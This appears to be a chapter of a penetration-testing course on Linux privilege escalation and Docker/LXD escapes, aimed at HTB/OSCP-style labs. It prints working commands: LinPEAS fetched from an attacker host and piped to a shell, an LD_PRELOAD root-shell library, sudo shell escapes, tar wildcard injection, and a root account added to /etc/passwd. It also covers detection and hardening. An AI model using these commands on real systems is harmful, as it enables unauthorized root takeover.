---
title: "Linux Privilege Escalation & Container Escape Basics"
description: "Complete Linux local privilege escalation playbook: manual & automated enumeration (LinPEAS, pspy64), sudo/LD_PRELOAD/GTFOBins, SUID/PATH/SO hijacking, capabilities, cron wildcards, internal services, kernel exploits, and Docker/LXD escapes."
chapter: 6
phase: "Privilege Escalation"
difficulty: "intermediate"
order: 6
tags: ["linux", "privesc", "suid", "sudo", "capabilities", "cron", "docker"]
relatedLinks:
  - label: "DevHub — HTB Walkthrough"
    href: "/labs/devhub/"
  - label: "Reactor — Easy Linux Notes"
    href: "/labs/reactor/"
---

## Mental Model

Linux privilege escalation identifies **where a `uid=0` (`root`) context executes, reads, or trusts user-controlled input**—a binary, script, environment variable, shared library search path, capability, cron wildcard, container socket, or localhost-only service (such as JupyterLab and internal root APIs in [DevHub](/labs/devhub/)).

---

## 1. Systematic Manual & Automated Enumeration

```bash
# Identity, groups, OS & kernel
id; whoami; groups
uname -a; cat /etc/os-release

# Sudo rights & listening internal-only services
sudo -l 2>/dev/null
ss -lntp                                  # Check 127.0.0.1 / ::1 admin ports!
ps auxf                                   # Check cmdline args for leaked tokens/passwords

# SUID/SGID binaries & Linux file capabilities
find / -perm -4000 -type f 2>/dev/null
find / -perm -2000 -type f 2>/dev/null
getcap -r / 2>/dev/null

# Scheduled tasks, writable dirs & environment variables
cat /etc/crontab; ls -la /etc/cron.*
systemctl list-timers --all 2>/dev/null
ls -la /home /opt /var/www /var/backups
env
```

### Automated Survey Tools

```bash
# LinPEAS (highlights writable services, CVEs, secrets, caps, Docker sockets)
curl -fsSL http://<ATTACKER_IP>:8000/linpeas.sh | sh
./linpeas.sh -a | tee /tmp/linpeas.out

# pspy64 (observes short-lived root cron jobs & scripts WITHOUT requiring root)
./pspy64 -pf -i 1000

# Kernel exploit correlation
./linux-exploit-suggester.sh
```

---

## 2. Sudo Abuse, `LD_PRELOAD` & GTFOBins

Always inspect `sudo -l` output carefully—including `env_keep`, `NOPASSWD`, wildcard patterns (`*`), and allowed arguments.

### `LD_PRELOAD` Shared Library Hijacking

If `sudo -l` reports **`env_keep+=LD_PRELOAD`**, the dynamic linker loads your `.so` into the root process *before* `main()` executes:

```c
// /tmp/shell.c
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
void _init() {
    unsetenv("LD_PRELOAD");
    setresuid(0, 0, 0);
    system("/bin/bash -p");
}
```

```bash
gcc -fPIC -shared -o /tmp/shell.so /tmp/shell.c -nostartfiles
sudo LD_PRELOAD=/tmp/shell.so <ALLOWED_CMD>
```

### Common GTFOBins Escapes

```bash
sudo find . -exec /bin/sh \; -quit
sudo awk 'BEGIN {system("/bin/sh")}'
sudo vim -c ':!/bin/sh'
sudo less /etc/profile         # inside less: !/bin/sh
sudo python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'
sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
```

---

## 3. SUID / SGID Binaries, `PATH` & Shared Library Hijacking

When a binary carries the **`SUID` bit (`-rwsr-xr-x`)**, the kernel executes it with the **owner's effective UID (`euid=0`)**.

```bash
# PATH hijacking (if custom SUID calls e.g. system("service apache2 restart"))
echo -e '#!/bin/bash\n/bin/bash -p' > /tmp/service && chmod +x /tmp/service
export PATH=/tmp:$PATH
/usr/local/bin/custom-suid

# Inspect missing shared libraries or writable RPATH/RUNPATH
ldd /usr/local/bin/custom-suid
readelf -d /usr/local/bin/custom-suid | grep -E 'RPATH|RUNPATH'
```

If a shared library is missing or loads from a writable directory, compile a malicious `.so` with `__attribute__((constructor))` executing `setresuid(0,0,0); system("/bin/bash -p");`.

---

## 4. Linux File Capabilities (`getcap`)

Capabilities split monolithic `root` power into granular flags stored in extended file attributes (`security.capability`). Certain capabilities grant immediate root:

| Capability | Escape Command |
|---|---|
| **`cap_setuid+ep`** (`python3`/`perl`/`node`) | `python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'` |
| **`cap_dac_read_search+ep`** (`tar`) | `tar czf /tmp/s.tgz /etc/shadow && tar xzf /tmp/s.tgz -C /tmp` |
| **`cap_dac_override+ep`** | Append root user to `/etc/passwd` or grant `ALL` in `/etc/sudoers` |

---

## 5. Cron Jobs & Wildcard Injection

Inspect `/etc/crontab`, `/etc/cron.d/*`, `/var/spool/cron/crontabs/*`, and `systemctl list-timers`.

- **Writable script:** append `chmod +s /bin/bash` or a reverse shell.
- **Tar wildcard injection:** if root runs `tar czf /backup/out.tar.gz *` inside a user-writable directory, filenames starting with `--` are parsed as **`tar` CLI options**:

```bash
echo -e '#!/bin/bash\nchmod +s /bin/bash' > shell.sh && chmod +x shell.sh
touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=sh shell.sh'
# Wait for cron -> execute: /bin/bash -p
```

---

## 6. Internal Services, Writable `/etc/passwd` & NFS

- **Localhost APIs & secrets:** Check `ss -lntp` and `/proc/<PID>/cmdline`. Root-owned Flask/Jupyter/MCP/Redis services bound to `127.0.0.1` frequently trust local callers.
- **Writable `/etc/passwd`:**

```bash
openssl passwd -6 'Pass123!'
# Append line: r00t:<HASH>:0:0:root:/root:/bin/bash
su r00t
```

- **NFS `no_root_squash`:** Mount from attacker host as `root`, copy `/bin/bash`, run `chmod +s`, then execute `/path/bash -p` locally as a standard user.

---

## 7. Group-Based & Container Escapes (`docker`, `lxd`)

If `id` includes **`docker`**, **`lxd`**, or **`disk`**, host takeover is immediate:

```bash
# docker group -> mount host root filesystem inside privileged container
docker run -v /:/mnt --rm -it alpine chroot /mnt /bin/sh

# Writable /var/run/docker.sock from inside a container
curl --unix-socket /var/run/docker.sock -X POST -H "Content-Type: application/json" \
  -d '{"Image":"alpine","Cmd":["chroot","/host","/bin/sh"],"Binds":["/:/host"]}' \
  http://localhost/containers/create
```

> **Warning:** Verify exact kernel and glibc versions before attempting kernel exploits (DirtyPipe `CVE-2022-0847`, PwnKit `CVE-2021-4034`, Baron Samedit `CVE-2021-3156`)—failed exploits can panic the host.

---

## 8. Mechanics, Limits & Defensive Telemetry

### Unix Permission, SUID, and Capability Mechanics
Linux access checks are not just a single UID comparison: a process has real, effective, and saved UIDs/GIDs plus supplementary groups, and file execution can change effective credentials through the SUID/SGID bits. The kernel honors SUID on scripts only in limited/ignored ways (Linux ignores SUID on scripts; interpreters may read them), so SUID escalation targets are usually ELF binaries or misconfigured wrappers. Scripts executed by a privileged process can still escalate via writable interpreter paths, arguments, environment, or imported modules.

- **SUID binaries:** GTFOBins catalogs binaries that can spawn a shell or execute commands under their effective UID. A SUID binary that drops privileges, sanitizes `PATH`, or uses absolute paths is harder to abuse; versions and build options matter.
- **Capabilities:** file capabilities are stored in `security.capability` and grant specific kernel capabilities to a program. Capabilities like `cap_setuid+ep` let a process change its UID to 0 (subject to capability semantics and UID mappings); `cap_dac_override+ep` bypasses file DAC checks; `cap_dac_read_search+ep` bypasses read/search. Capability-bearing interpreters are especially dangerous; check `getcap -r /` and inspect whether the binary drops capabilities before running user code.
- **`sudo`:** `sudo -l` shows the invoking user's rules, including `env_keep` and `SETENV` behavior, command wildcards, and `NOPASSWD`. A wildcard like `/bin/cat *` may allow reading arbitrary files, while `sudoedit` with writable editor/file paths or GTFOBins commands can spawn shells. Modern sudo has `use_pty`, timestamp records, and policy plugins; `sudo -l` output alone may omit environment restrictions or require a password.
- **`LD_PRELOAD`/`LD_LIBRARY_PATH`:** the dynamic linker ignores privileged-environment variables (`LD_PRELOAD`, `LD_LIBRARY_PATH`) when executing SUID/SGID binaries or set-capability binaries for security; the classic `LD_PRELOAD` attack applies when a privileged `sudo` command preserves the variable via `env_keep` or when the target runs without elevated privilege. The `_init`/constructor runs when the library is loaded.
- **Library search and `RPATH`/`RUNPATH`:** `ldd` can run the loader and is not safe on untrusted binaries; `readelf -d` is safer for inspection. `$ORIGIN` RPATH, missing libraries, and writable library directories can create hijack opportunities. `LD_AUDIT` is another linker mechanism restricted for privileged binaries.
- **`/etc/passwd` and NFS:** `/etc/passwd` is usually world-readable but root-writable; writable `/etc/passwd` lets you add a UID 0 account (using the appropriate crypt hash). NFS `no_root_squash` trust depends on export options and `AUTH_SYS` UID mapping; showmount reveals exports but not necessarily full option lists.

### Cron, Wildcards, and Race/Environment Issues
Cron/timer jobs run with the job owner's credentials, often root, and may have a minimal `PATH` and environment. Writable scripts or files in directories used by root jobs are direct escalation paths. Wildcard injection works because shells expand `*` into filenames that start with `-`, which the target utility may parse as options (`tar --checkpoint-action`, `rsync -e`, `zip -T --unzip-command`, etc.); the exact flag varies by utility and version. `pspy` observes `/proc` process creation polling without root if procfs allows it; it can miss very short-lived processes or be blocked by hidepid/namespace restrictions. Kernel exploits such as the named CVEs require matching vulnerable versions and can crash containers/hosts; check kernel build and distro backports before use.

### Containers and Group Escapes
Membership in `docker` or access to a writable `docker.sock` is effectively root on the host (the Docker daemon runs as root and can mount host paths or start privileged containers). `lxd` membership can allow privileged container creation depending on configuration and image availability. Other group memberships (`disk`, `shadow`, `sudo`) have direct or indirect impact. Container escapes exploit namespace/capability/volume misconfigurations or kernel vulnerabilities; being root inside a container is not root on the host by itself, but the blast radius depends on capabilities, seccomp, AppArmor/SELinux, user namespaces, mounted sockets, and host-path volumes. Do not assume an escape works without checking those boundaries.

### Detection & Telemetry
Linux auditd (`execve`, `setuid`/`setresuid`, file watches on `/etc/passwd`, `/etc/sudoers`, `/etc/cron*`, `/etc/ld.so.preload`), `sysmon-for-linux`/eBPF process telemetry, systemd journal, shell history, and `sudo` logs provide visibility. High-value sequences include a web/service account spawning a shell, unusual `sudo` argument patterns, SUID binary execution with suspicious environment/args, writes to privileged config files, new cron jobs, and container processes spawning outside expected cgroups. Recall that auditd configurations and log integrity need protection; attackers with root can stop auditing, so remote log shipping and integrity monitoring matter.

### Operational Limits
Automated enumerators are noisy and sometimes outdated; GTFOBins payloads depend on binary flags and version. Avoid destructive tests (e.g., modifying `/etc/passwd` or overwriting system binaries) unless explicitly authorized and reversible; prefer copying to a test path or showing read-only proof. Record exact commands and roll back changes during cleanup.

---

## 9. Detection, Hardening & Exam Checklist

**Detection & Hardening:**
- Deploy `auditd` rules monitoring `execve` with `euid=0` from service accounts and writes to `/etc/passwd`, `/etc/sudoers`, and `/etc/cron*`.
- Avoid passing secrets on command lines (world-readable via `/proc/<PID>/cmdline`).
- Never assign `docker`/`lxd` groups to untrusted users; enforce `root_squash` on NFS and explicit absolute paths + `NOEXEC` in `sudoers`.
- Run services with least privilege and no shell; enable SELinux/AppArmor; patch kernel/libc; restrict writable service/config files and use `use_pty`/logging in sudo.

**HTB / THM / OSCP Exam Checklist:**
1. Run `sudo -l`, `id`, `ss -lntp`, and `ps auxf` first.
2. Check SUID/SGID and `getcap -r / 2>/dev/null` against GTFOBins.
3. Run `pspy64` for 2–3 minutes to catch short-lived root cron jobs.
4. Hunt `/opt`, `/var/www`, `/var/backups`, and home dirs for `.db`, `.env`, `.git`, SSH keys, and backups.
5. Check `docker`/`lxd`/`disk` groups and `/var/run/docker.sock`.
6. Use kernel exploits only after configuration and credential paths are exhausted.

---

## References

- GTFOBins — [Unix Binaries Security Bypass Catalog](https://gtfobins.github.io/)
- HackTricks — [Linux Privilege Escalation Checklist](https://hacktricks.wiki/en/linux-hardening/main-system-information/linux-privilege-escalation-checklist.html)
- MITRE ATT&CK — [T1548.001/003: Setuid & Sudo](https://attack.mitre.org/techniques/T1548/) & [T1611: Escape to Host](https://attack.mitre.org/techniques/T1611/)
